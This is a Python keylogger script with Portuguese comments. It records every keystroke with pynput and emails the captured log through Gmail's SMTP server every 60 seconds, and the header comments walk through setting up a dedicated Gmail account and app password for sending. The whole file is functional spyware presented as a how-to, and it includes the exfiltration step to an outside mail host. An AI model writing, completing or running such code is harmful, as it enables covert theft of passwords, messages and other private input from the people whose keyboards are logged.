# Para mandarmos as atualizações no keylogger direto para nosso email, precisaremos criar um e-mail novo especificamente para isso e ativar
# a verificação em duas etapas nesse e-mail. Após isso, entrando no link https://myaccount.google.com/apppasswords
# precisaremos criar uma senha exclusiva para o aplicativo python, que será gerada automaticamente pelo google. Essa senha é exclusiva
# para o envio de e-mails via aplicativos.

from pynput import keyboard # Captura de teclas
import smtplib # Envio de e-mail
from email.mime.text import MIMEText # Formata o conteúdo como mensagem de texto
from threading import Timer # Agenda o envio de e-mails periodicamente

log = ""

# CONFIGURAÇÕES DE E-MAIL
EMAIL_ORIGEM = "insiraemailescolhido@gmail.com"
EMAIL_DESTINO = "insiraemailescolhido@gmail.com" # pode ser o mesmo ou dois e-mails diferentes
SENHA_EMAIL = "senhagoogle" # senha gerada pelo link do google

def enviar_email(): # Pega as teclas digitadas e envia o e-mail
    global log # Armazenar as teclas digitadas temporariamente
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger" # Título do e-mail
        msg['From'] = EMAIL_ORIGEM # Quem envia o e-mail
        msg['To'] =  EMAIL_DESTINO # E-mail de destino
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587) # Utiliza o servidor SMTP do Gmail e a porta 587(SMTP)
            server.starttls() # Iniciando
            server.login(EMAIL_ORIGEM, SENHA_EMAIL) # Entrando
            server.send_message(msg) # Enviando mensagem
            server.quit() # Fechando servidor
        except Exception as e:
            print("Erro ao enviar: ", e)
    
        log = ""

    # Agendar o envio do e-mail a cada 60 segundos, chamando a função enviar_email
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += " [<] "
        elif key == keyboard.Key.esc:
            log += " [ESC] "
        else:
            pass # Ignora todo o resto

# Inicia o keylogger e o envio automático
with keyboard.Listener(on_press = on_press) as listener:
    enviar_email()
    listener.join()